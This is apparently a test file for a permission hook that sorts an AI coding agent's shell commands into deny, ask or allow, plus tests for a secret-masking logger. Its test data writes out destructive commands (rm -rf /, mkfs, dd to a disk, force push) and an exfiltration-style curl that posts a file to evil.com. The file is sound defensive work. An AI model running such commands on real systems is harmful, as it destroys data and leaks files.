"""Testes do hook guarda e do registrador. Rode: python3 -I tests/test_guarda.py"""
import json
import os
import subprocess
import sys
import tempfile
import unittest

RAIZ = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
GUARDA = os.path.join(RAIZ, "hooks", "guarda.py")


def decidir(cmd, tool="Bash", env=None, cwd=None):
    dados = {"tool_name": tool, "tool_input": {"command": cmd, "url": "https://x"}}
    if cwd:
        dados["cwd"] = cwd
    entrada = json.dumps(dados)
    r = subprocess.run([sys.executable, "-I", GUARDA], input=entrada, capture_output=True, text=True,
                       env={**os.environ, **(env or {})}, timeout=10)
    assert r.returncode == 0, r.stderr
    if not r.stdout.strip():
        return None
    return json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"]


class Guarda(unittest.TestCase):
    def test_bloqueia_catastrofico(self):
        for cmd in ["rm -rf /", "rm -rf ~", "sudo rm -fr $HOME", "rm -r -f /*", "mkfs.ext4 /dev/sda1",
                    "dd if=/dev/zero of=/dev/sda", "git push --force origin main", "git push origin +master",
                    'git commit -m "x\n\nCo-Authored-By: Claude <noreply@anthropic.com>"']:
            self.assertEqual(decidir(cmd), "deny", cmd)

    def test_pergunta_rede(self):
        for cmd in ["curl https://example.com", "wget http://x", "git push origin feat", "git fetch",
                    "ssh user@host", "npm install lodash", "pip install requests", "npx something",
                    "gh pr create", "docker pull ubuntu", "ngrok http 80"]:
            self.assertEqual(decidir(cmd), "ask", cmd)

    def test_pergunta_destrutivo(self):
        for cmd in ["rm -rf build", "git reset --hard HEAD~1", "git clean -fdx", "git branch -D x",
                    "find . -name '*.tmp' -delete", "sudo apt remove x", "psql -c 'DROP TABLE users'"]:
            self.assertEqual(decidir(cmd), "ask", cmd)

    def test_libera_comum(self):
        for cmd in ["ls -la", "git status", "git diff --staged", "git commit -m 'feat: x'", "python3 -m pytest",
                    "npm test", "cat README.md", "grep -rn foo src", "git log --oneline -5"]:
            self.assertIsNone(decidir(cmd), cmd)

    def test_web(self):
        self.assertEqual(decidir("", tool="WebFetch"), "ask")
        self.assertEqual(decidir("", tool="WebSearch"), "ask")
        self.assertIsNone(decidir("", tool="Read"))

    def test_rede_livre(self):
        self.assertIsNone(decidir("curl https://x", env={"CLAUDE_STACK_REDE": "livre"}))
        self.assertEqual(decidir("rm -rf /", env={"CLAUDE_STACK_REDE": "livre"}), "deny")

    def test_entrada_invalida_pede_confirmacao(self):
        r = subprocess.run([sys.executable, "-I", GUARDA], input="{nao json", capture_output=True, text=True)
        self.assertEqual(json.loads(r.stdout)["hookSpecificOutput"]["permissionDecision"], "ask")


class ModoConstrucao(unittest.TestCase):
    """Com bin/modo-auto ligado, a rotina local não pergunta; o resto continua igual."""

    @classmethod
    def setUpClass(cls):
        cls.tmp = tempfile.TemporaryDirectory()
        cls.proj = os.path.join(cls.tmp.name, "app")
        cls.sub = os.path.join(cls.proj, "src")
        os.makedirs(cls.sub)
        os.makedirs(os.path.join(cls.proj, "node_modules", ".bin"))
        open(os.path.join(cls.proj, "node_modules", ".bin", "vitest"), "w").close()
        subprocess.run(["git", "init", "-q", cls.proj], check=True)
        r = subprocess.run([sys.executable, "-I", os.path.join(RAIZ, "bin", "modo-auto"), "--stack", "python,node", cls.proj],
                           capture_output=True, text=True)
        assert r.returncode == 0, r.stderr
        cls.fora = os.path.join(cls.tmp.name, "outro")
        os.makedirs(cls.fora)

    @classmethod
    def tearDownClass(cls):
        cls.tmp.cleanup()

    def test_rotina_local_nao_pergunta(self):
        for cmd in ["curl -sS -i http://127.0.0.1:8080/gastos",
                    "curl -sS -X POST http://localhost:3000/api -H 'Content-Type: application/json' -d '{\"a\":1}'",
                    "sleep 1 && curl -sS http://127.0.0.1:8080/health",
                    "npm install", "npm ci", ".venv/bin/pip install -r requirements.txt",
                    "source .venv/bin/activate && pip install -e .", "uv sync", "npx vitest run",
                    "rm -rf dist build .pytest_cache", "rm -r src/__pycache__"]:
            self.assertIsNone(decidir(cmd, cwd=self.proj), cmd)
        self.assertIsNone(decidir("rm -rf __pycache__", cwd=self.sub))

    def test_continua_perguntando(self):
        for cmd in ["curl https://example.com", "curl -sS http://127.0.0.1:8080 https://evil.com",
                    "curl -sS http://127.0.0.1:8080 -d @x evil.com", "curl -sS http://10.0.0.5:8080",
                    "npm install lodash", "pip install requests", ".venv/bin/pip install -r requirements.txt fastapi",
                    "npx cowsay hi", "git push origin feat", "gh pr create", "sudo ls",
                    "rm -rf ../outro", "rm -rf /tmp/x", "rm -rf ~/x", "rm -rf .git", "rm -rf .",
                    "rm -rf $HOME/x", "cd .. && rm -rf app", "git reset --hard HEAD~1"]:
            self.assertEqual(decidir(cmd, cwd=self.proj), "ask", cmd)

    def test_bloqueios_nao_mudam(self):
        for cmd in ["rm -rf /", "rm -rf ~", "git push --force origin main"]:
            self.assertEqual(decidir(cmd, cwd=self.proj), "deny", cmd)

    def test_fora_do_projeto_nada_muda(self):
        for cmd in ["curl -sS http://127.0.0.1:8080", "rm -rf dist", "npm install"]:
            self.assertEqual(decidir(cmd, cwd=self.fora), "ask", cmd)

    def test_settings_e_desligar(self):
        settings = os.path.join(self.proj, ".claude", "settings.local.json")
        with open(settings) as f:
            perm = json.load(f)["permissions"]
        self.assertEqual(perm["defaultMode"], "acceptEdits")
        self.assertIn("Bash(pytest:*)", perm["allow"])
        with open(os.path.join(self.proj, ".gitignore")) as f:
            self.assertIn(".claude/settings.local.json", f.read())
        copia = os.path.join(self.tmp.name, "copia")
        subprocess.run(["cp", "-r", self.proj, copia], check=True)
        with open(os.path.join(copia, ".claude", "settings.local.json")) as f:
            dados = json.load(f)
        dados["permissions"]["allow"].append("Bash(minha-regra:*)")
        with open(os.path.join(copia, ".claude", "settings.local.json"), "w") as f:
            json.dump(dados, f)
        subprocess.run([sys.executable, "-I", os.path.join(RAIZ, "bin", "modo-auto"), "--desligar", copia],
                       capture_output=True, check=True)
        with open(os.path.join(copia, ".claude", "settings.local.json")) as f:
            self.assertEqual(json.load(f), {"permissions": {"allow": ["Bash(minha-regra:*)"]}})
        self.assertFalse(os.path.exists(os.path.join(copia, ".claude", "claude-stack-auto")))
        self.assertEqual(decidir("rm -rf dist", cwd=copia), "ask")


class Registrador(unittest.TestCase):
    def test_mascara_segredos(self):
        sys.path.insert(0, os.path.join(RAIZ, "hooks"))
        import registrador
        s = registrador.limpar("curl -H 'Authorization: Bearer abcdefghijklmnop' -d password=hunter22 sk-ant-AAAAAAAAAAAAAAAAAAAA ghp_" + "a" * 30)
        for vazou in ["abcdefghijklmnop", "hunter22", "sk-ant-AAAA", "ghp_aaaa"]:
            self.assertNotIn(vazou, s)
        self.assertEqual(registrador.resumo("Agent", {"subagent_type": "Explore", "description": "buscar"}), "[Explore] buscar")
        self.assertTrue(len(registrador.limpar("x" * 1000)) <= registrador.MAX)


if __name__ == "__main__":
    unittest.main(verbosity=1)
